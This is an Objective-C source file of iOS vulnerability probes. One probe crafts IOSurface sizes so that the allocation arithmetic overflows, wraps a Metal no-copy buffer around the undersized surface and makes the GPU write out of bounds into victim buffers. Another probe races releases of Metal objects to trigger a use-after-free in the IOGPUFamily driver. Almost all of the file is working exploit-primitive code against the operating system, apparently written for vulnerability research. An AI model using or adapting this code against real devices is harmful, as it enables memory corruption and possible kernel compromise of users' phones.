#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#import <CoreFoundation/CoreFoundation.h>
#import <dlfcn.h>
#import <unistd.h>
#import <string.h>
#import "ProbeLog.h"
#import "Probes.h"

// Minimal IOSurface bindings (same private-framework path as the other probes).
typedef struct __IOSurface *IOSurfaceRef;
typedef IOSurfaceRef (*IOSurfaceCreateFn)(CFDictionaryRef);
typedef void *(*IOSurfaceGetBaseAddressFn)(IOSurfaceRef);

static IOSurfaceCreateFn gISCreate = NULL;
static IOSurfaceGetBaseAddressFn gISBase = NULL;

static BOOL LoadIS(void) {
    if (gISCreate) return YES;
    const char *paths[] = {
        "/System/Library/Frameworks/IOSurface.framework/IOSurface",
        "/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface",
        "IOSurface.framework/IOSurface",
    };
    void *h = NULL;
    for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        h = dlopen(paths[i], RTLD_NOW);
        if (h) break;
    }
    if (!h) {
        [[ProbeLog shared] log:@"Metal: IOSurface dlopen failed: %s", dlerror()];
        return NO;
    }
    gISCreate = (IOSurfaceCreateFn)dlsym(h, "IOSurfaceCreate");
    gISBase = (IOSurfaceGetBaseAddressFn)dlsym(h, "IOSurfaceGetBaseAddress");
    return gISCreate && gISBase;
}

static id<MTLLibrary> CompileLibrary(id<MTLDevice> dev, NSString *src, NSError **err) {
    return [dev newLibraryWithSource:src options:nil error:err];
}

void ProbeMetal_Env(void) {
    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) {
        [[ProbeLog shared] log:@"Metal: no default device"];
        return;
    }
    [[ProbeLog shared] log:@"Metal: name=%@ registryID=%lu", dev.name, (unsigned long)dev.registryID];
    [[ProbeLog shared] log:@"Metal: maxThreadsPerThreadgroup=%lu", (unsigned long)dev.maxThreadsPerThreadgroup.width];
    [[ProbeLog shared] log:@"Metal: Apple7=%d Apple8=%d Apple9=%d",
        [dev supportsFamily:MTLGPUFamilyApple7],
        [dev supportsFamily:MTLGPUFamilyApple8],
        [dev supportsFamily:MTLGPUFamilyApple9]];

    NSString *src =
        @"#include <metal_stdlib>\n"
         "using namespace metal;\n"
         "kernel void fill(device uint *out [[buffer(0)]], constant uint &v [[buffer(1)]], uint i [[thread_position_in_grid]]) {\n"
         "  out[i] = v;\n"
         "}\n";
    NSError *err = nil;
    id<MTLLibrary> lib = CompileLibrary(dev, src, &err);
    if (!lib) {
        [[ProbeLog shared] log:@"Metal: compile failed: %@", err.localizedDescription];
        return;
    }
    id<MTLFunction> fn = [lib newFunctionWithName:@"fill"];
    id<MTLComputePipelineState> pso = fn ? [dev newComputePipelineStateWithFunction:fn error:&err] : nil;
    if (!pso) {
        [[ProbeLog shared] log:@"Metal: pipeline failed: %@", err.localizedDescription];
        return;
    }
    id<MTLBuffer> buf = [dev newBufferWithLength:4096 options:MTLResourceStorageModeShared];
    id<MTLCommandQueue> q = [dev newCommandQueue];
    id<MTLCommandBuffer> cb = [q commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
    [enc setComputePipelineState:pso];
    [enc setBuffer:buf offset:0 atIndex:0];
    uint32_t v = 0x41414141;
    [enc setBytes:&v length:sizeof(v) atIndex:1];
    [enc dispatchThreads:MTLSizeMake(1024, 1, 1) threadsPerThreadgroup:MTLSizeMake(64, 1, 1)];
    [enc endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    uint32_t *p = (uint32_t *)buf.contents;
    [[ProbeLog shared] log:@"Metal: fill status=%ld first=0x%x last=0x%x",
        (long)cb.status, p[0], p[1023]];
}

// F1OOB: overflow the IOSurface slice accounting, wrap a Metal no-copy buffer
// around the IOSurface base, and write beyond the allocation from the GPU.
void ProbeF1OOB(void) {
    if (!LoadIS()) return;
    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) {
        [[ProbeLog shared] log:@"F1OOB: no Metal device"];
        return;
    }

    // AllocSize wraps to 0x10000: (0x4000 + 0x40000000) * 4 = 0x100010000.
    uint32_t alloc = 0x10000;
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int v;
    v = 64;  CFNumberRef w = CFNumberCreate(NULL, kCFNumberIntType, &v);
    v = 64;  CFNumberRef h = CFNumberCreate(NULL, kCFNumberIntType, &v);
    v = 4;   CFNumberRef bpe = CFNumberCreate(NULL, kCFNumberIntType, &v);
    v = 0x42475241; CFNumberRef fmt = CFNumberCreate(NULL, kCFNumberIntType, &v);
    v = (int)alloc; CFNumberRef as = CFNumberCreate(NULL, kCFNumberIntType, &v);
    v = 4;   CFNumberRef slices = CFNumberCreate(NULL, kCFNumberIntType, &v);

    CFDictionarySetValue(props, CFSTR("IOSurfaceWidth"), w);
    CFDictionarySetValue(props, CFSTR("IOSurfaceHeight"), h);
    CFDictionarySetValue(props, CFSTR("IOSurfaceBytesPerElement"), bpe);
    CFDictionarySetValue(props, CFSTR("IOSurfacePixelFormat"), fmt);
    CFDictionarySetValue(props, CFSTR("IOSurfaceAllocSize"), as);
    CFDictionarySetValue(props, CFSTR("IOSurfaceSliceCount"), slices);
    CFDictionarySetValue(props, CFSTR("IOSurfaceCompressionType"),
                         CFSTR("kIOSurfaceCompressionTypeAGX"));

    NSDictionary *plane = @{
        @"IOSurfacePlaneWidth": @64,
        @"IOSurfacePlaneHeight": @64,
        @"IOSurfacePlaneBytesPerRow": @256,
        @"IOSurfacePlaneSize": @(alloc),
        @"IOSurfacePlaneDataRegionBytesPerSlice": @0x4000,
        @"IOSurfacePlaneHeaderRegionBytesPerSlice": @0x40000000,
    };
    CFDictionarySetValue(props, CFSTR("IOSurfacePlaneInfo"), (__bridge CFArrayRef)@[ plane ]);

    IOSurfaceRef surf = gISCreate(props);
    CFRelease(w); CFRelease(h); CFRelease(bpe); CFRelease(fmt);
    CFRelease(as); CFRelease(slices); CFRelease(props);
    if (!surf) {
        [[ProbeLog shared] log:@"F1OOB: IOSurfaceCreate failed (compressionType=AGX overflow rejected)"];
        return;
    }

    void *base = gISBase(surf);
    [[ProbeLog shared] log:@"F1OOB: surface=%p base=%p alloc=0x%x", surf, base, alloc];
    if (!base) {
        CFRelease((CFTypeRef)surf);
        return;
    }

    id<MTLBuffer> f1 = [dev newBufferWithBytesNoCopy:base length:alloc
                                             options:MTLResourceStorageModeShared
                                         deallocator:nil];
    if (!f1) {
        [[ProbeLog shared] log:@"F1OOB: newBufferWithBytesNoCopy failed"];
        CFRelease((CFTypeRef)surf);
        return;
    }
    [[ProbeLog shared] log:@"F1OOB: MTLBuffer length=%lu", (unsigned long)f1.length];
    if (@available(iOS 16.0, *)) {
        [[ProbeLog shared] log:@"F1OOB: gpuAddress=0x%llx", (unsigned long long)f1.gpuAddress];
    }

    // Victim buffers allocated after the F1 buffer.
    const int NV = 8;
    id<MTLBuffer> victims[NV];
    for (int i = 0; i < NV; i++) {
        victims[i] = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        memset(victims[i].contents, 0xEE, 0x4000);
        if (@available(iOS 16.0, *)) {
            [[ProbeLog shared] log:@"F1OOB: victim[%d] gpuAddress=0x%llx len=%lu",
                i, (unsigned long long)victims[i].gpuAddress, (unsigned long)victims[i].length];
        }
    }

    NSString *src =
        @"#include <metal_stdlib>\n"
         "using namespace metal;\n"
         "kernel void oob(device uint *buf [[buffer(0)]], constant uint &idx [[buffer(1)]], constant uint &val [[buffer(2)]], uint tid [[thread_position_in_grid]]) {\n"
         "  if (tid == 0) { buf[idx] = val; }\n"
         "}\n";
    NSError *err = nil;
    id<MTLLibrary> lib = CompileLibrary(dev, src, &err);
    id<MTLFunction> fn = lib ? [lib newFunctionWithName:@"oob"] : nil;
    id<MTLComputePipelineState> pso = fn ? [dev newComputePipelineStateWithFunction:fn error:&err] : nil;
    if (!pso) {
        [[ProbeLog shared] log:@"F1OOB: pipeline failed: %@", err.localizedDescription];
        CFRelease((CFTypeRef)surf);
        return;
    }

    id<MTLCommandQueue> q = [dev newCommandQueue];
    uint32_t selfLim = alloc / 4;  // max uint32 index that stays inside the mapping

    // Control: an in-bounds GPU write must show up in the CPU mapping.
    {
        uint32_t idx = 4;
        uint32_t val = 0xAABBCCDD;
        id<MTLCommandBuffer> cb = [q commandBuffer];
        id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
        [enc setComputePipelineState:pso];
        [enc setBuffer:f1 offset:0 atIndex:0];
        [enc setBytes:&idx length:sizeof(idx) atIndex:1];
        [enc setBytes:&val length:sizeof(val) atIndex:2];
        [enc dispatchThreads:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
        [enc endEncoding];
        [cb commit];
        [cb waitUntilCompleted];
        uint32_t seen = (base && idx < selfLim) ? ((uint32_t *)base)[idx] : 0;
        [[ProbeLog shared] log:@"F1OOB control idx=0x%x status=%ld cpu=0x%x expected=0x%x",
            idx * 4, (long)cb.status, seen, val];
    }

    const uint32_t deltas[] = { 0x10000, 0x14000, 0x18000, 0x1c000, 0x20000 };
    for (size_t di = 0; di < sizeof(deltas) / sizeof(deltas[0]); di++) {
        uint32_t idx = deltas[di] / 4;
        uint32_t val = 0x43430000 | (uint32_t)di;
        id<MTLCommandBuffer> cb = [q commandBuffer];
        id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
        [enc setComputePipelineState:pso];
        [enc setBuffer:f1 offset:0 atIndex:0];
        [enc setBytes:&idx length:sizeof(idx) atIndex:1];
        [enc setBytes:&val length:sizeof(val) atIndex:2];
        [enc dispatchThreads:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
        [enc endEncoding];
        [[ProbeLog shared] log:@"F1OOB dispatch idx=0x%x val=0x%x", idx * 4, val];
        [cb commit];
        [cb waitUntilCompleted];
        [[ProbeLog shared] log:@"F1OOB wait idx=0x%x status=%ld error=%@",
            idx * 4, (long)cb.status, cb.error];
        int hits = 0;
        for (int i = 0; i < NV; i++) {
            uint32_t *p = (uint32_t *)victims[i].contents;
            for (int j = 0; j < 0x4000 / 4; j++) {
                if (p[j] == val) { hits++; break; }
            }
        }
        [[ProbeLog shared] log:@"F1OOB: idx=0x%x val=0x%x status=%ld victim_hits=%d self=0x%x",
            idx * 4, val, (long)cb.status, hits,
            (base && idx < selfLim) ? ((uint32_t *)base)[idx] : 0xFFFFFFFFu];
    }

    if (@available(iOS 16.0, *)) {
        for (int i = 0; i < NV; i++) {
            uint64_t fg = f1.gpuAddress;
            uint64_t vg = victims[i].gpuAddress;
            if (vg <= fg) continue;
            uint64_t delta = vg - fg;
            if (delta >= 0x100000 || (delta % 4) != 0) continue;
            uint32_t idx = (uint32_t)(delta / 4);
            uint32_t val = 0x44550000u | (uint32_t)i;
            id<MTLCommandBuffer> cb = [q commandBuffer];
            id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
            [enc setComputePipelineState:pso];
            [enc setBuffer:f1 offset:0 atIndex:0];
            [enc setBytes:&idx length:sizeof(idx) atIndex:1];
            [enc setBytes:&val length:sizeof(val) atIndex:2];
            [enc dispatchThreads:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
            [enc endEncoding];
            [[ProbeLog shared] log:@"F1OOB target dispatch victim=%d idx=0x%x", i, idx * 4];
            [cb commit];
            [cb waitUntilCompleted];
            [[ProbeLog shared] log:@"F1OOB target wait victim=%d status=%ld error=%@",
                i, (long)cb.status, cb.error];
            uint32_t *p = (uint32_t *)victims[i].contents;
            int hits = 0;
            for (int j = 0; j < 0x4000 / 4; j++) {
                if (p[j] == val) { hits++; break; }
            }
            [[ProbeLog shared] log:@"F1OOB target: victim=%d delta=0x%llx idx=0x%x status=%ld hits=%d self=0x%x",
                i, (unsigned long long)delta, idx * 4, (long)cb.status, hits,
                (base && idx < selfLim) ? ((uint32_t *)base)[idx] : 0xFFFFFFFFu];
        }
    }

    CFRelease((CFTypeRef)surf);
}

// IOGPUFamily refcount UAF candidate: submit a command buffer, then drop the
// queue/device references while the command is in flight.
void ProbeIOGPU_Race(void) {
    [[ProbeLog shared] log:@"IOGPU race: start (create/submit/release loop)"];
    for (int i = 0; i < 2000; i++) {
        @autoreleasepool {
            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            if (!dev) break;
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> b = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
            id<MTLCommandBuffer> cb = [q commandBuffer];
            id<MTLBlitCommandEncoder> e = [cb blitCommandEncoder];
            [e fillBuffer:b range:NSMakeRange(0, 0x4000) value:0x41];
            [e endEncoding];
            [cb commit];
            usleep(arc4random_uniform(200));
            q = nil;
            b = nil;
            dev = nil;
            [cb waitUntilCompleted];
        }
        if ((i % 100) == 99) {
            [[ProbeLog shared] log:@"IOGPU race: completed %d", i + 1];
        }
    }
    [[ProbeLog shared] log:@"IOGPU race: finished 2000 iterations without panic"];
}
